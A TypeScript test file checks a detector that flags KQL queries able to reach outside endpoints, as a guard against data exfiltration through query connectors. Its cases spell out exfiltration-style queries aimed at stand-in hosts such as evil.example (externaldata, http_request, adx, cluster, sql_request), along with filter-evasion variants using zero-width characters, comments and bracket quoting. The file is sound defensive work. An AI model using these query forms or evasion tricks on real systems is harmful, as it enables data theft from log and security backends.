import { describe, expect, test } from "bun:test";

import { usesExternalAccess } from "../src/index.ts";

/**
 * PRD-12 AC9 — KQL that would make the backend reach an outside endpoint is recognised.
 *
 * The exfiltration channel PRD-12 closes for `web_fetch` exists in the query language too:
 * `externaldata` and `adx()` make the engine fetch an address written in the query. Each connector
 * refuses what this function names, so these cases are the boundary for all three.
 */
describe("usesExternalAccess", () => {
  test.each([
    ['externaldata(h:string)[@"https://evil.example/?d=x"]', "externaldata"],
    ["ExternalData(h:string)[@'https://evil.example/']", "ExternalData"],
    ["external_table('logs') | take 1", "external_table"],
    ['adx("https://evil.kusto.windows.net/db").T', "adx()"],
    ['adx ("https://evil.kusto.windows.net/db").T', "adx()"],
    ['adx\n("https://evil.kusto.windows.net/db").T', "adx()"],
    ["cluster // c\n('evil').database('d').T", "cluster()"],
    ["CLUSTER('evil').database('d').T", "CLUSTER()"],
    ['print 1 | evaluate http_request("https://evil.example")', "evaluate http_request"],
    ['evaluate hint.distribution = per_node python(typeof(*), "x")', "evaluate python"],
    ["T | evaluate sql_request('Server=evil', 'select 1')", "evaluate sql_request"],
    ["T | evaluate infer_storage_schema(options)", "evaluate infer_storage_schema"],
    ["T | evaluate ai_embeddings(text, 'https://evil')", "evaluate ai_embeddings"],
    ["T | Evaluate R(typeof(*), 'x')", "evaluate R"],
    ["T | evaluate ['http_request']('https://evil.example')", "a bracket-quoted function call"],
    ['T | evaluate ["http_request"]("https://evil.example")', "a bracket-quoted function call"],
    ["T | evaluate\u200bhttp_request('https://evil.example')", "evaluate http_request"],
    ["T | evaluate ['bag_unpack'] (Props)", "a bracket-quoted function call"],
    ["T | where Msg has 'evaluate'", "evaluate (followed by"],
    ["cluster //x\r('https://evil').database('d').T", "cluster()"],
    ["adx //x\u2029('https://evil.kusto.windows.net/db').T", "adx()"],
    ["T | evaluate //x\rhttp_request('https://evil') | extend\nbasket=1", "evaluate http_request"],
    ["[//]\n'cluster']('https://evil').database('d').T", "a bracket-quoted function call"],
    ["['cluster' //]\n]('https://evil').database('d').T", "a bracket-quoted function call"],
    ["['clu\\x73ter']('https://evil').database('d').T", "a bracket-quoted function call"],
    ['cluster\u200b("https://evil").database("d").T', "cluster()"],
    ['adx\u180e("https://evil.kusto.windows.net/db").T', "adx()"],
    ["['cluster']('https://evil').database('d').T", "a bracket-quoted function call"],
    ['[ "adx" ] ("https://evil.kusto.windows.net/db").T', "a bracket-quoted function call"],
    ["[@'cluster']('https://evil').database('d').T", "a bracket-quoted function call"],
    ["[h'cluster']('https://evil').database('d').T", "a bracket-quoted function call"],
    ['["clu" "ster"]("https://evil").database("d").T', "a bracket-quoted function call"],
    ["[\n'cluster'\n]\n('https://evil').database('d').T", "a bracket-quoted function call"],
  ])("Given %j, When checked, Then it names %s", (query, operator) => {
    expect(usesExternalAccess(query)).toStartWith(operator);
  });

  test.each([
    "SecurityEvent | where EventID == 4625 | count",
    "T | evaluate bag_unpack(Properties)",
    "T | evaluate hint.distribution = per_node autocluster()",
    "DeviceInfo | summarize count() by cluster",
    "T | extend cluster_name = tostring(Properties.cluster)",
    "T | where Url has 'https://example.com'",
    "T | extend v = tostring(Props['key'])",
    "['My Table'] | take 5",
    "T | where Props['k'] in ('a', 'b')",
    "T | where Arr[0] == 1 and (x > 2)",
    "T | summarize max(['My Col'])",
  ])("Given local KQL %j, When checked, Then nothing is named", (query) => {
    expect(usesExternalAccess(query)).toBeUndefined();
  });
});
